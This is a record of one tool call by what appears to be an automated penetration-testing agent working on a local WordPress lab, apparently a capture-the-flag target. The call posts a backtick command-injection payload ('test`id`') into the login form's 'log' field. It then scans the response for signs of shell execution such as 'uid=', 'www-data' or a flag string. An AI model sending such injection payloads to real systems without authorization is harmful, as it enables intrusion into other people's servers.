# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对wp-login.php的log参数发送反引号id命令注入payload检测回显

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试wp-login.php的log参数是否存在命令注入回显或时间延迟","directly_call_identifier":"cmdi_test_wp_login_log_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: wordpress_test_cookie=WP+Cookie+check","keyword":"uid=","method":"POST","post-params":"log=test%60id%60\u0026pwd=x\u0026wp-submit=Acceder\u0026redirect_to=http%3A%2F%2F127.0.0.1%3A32798%2Fwp-admin%2F\u0026testcookie=1","redirect-times":0,"regexp-match":"uid=|root|www-data|flag\\{","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32798/wp-login.php"},"human_readable_thought":"对wp-login.php的log参数发送反引号id命令注入payload检测回显"}
```

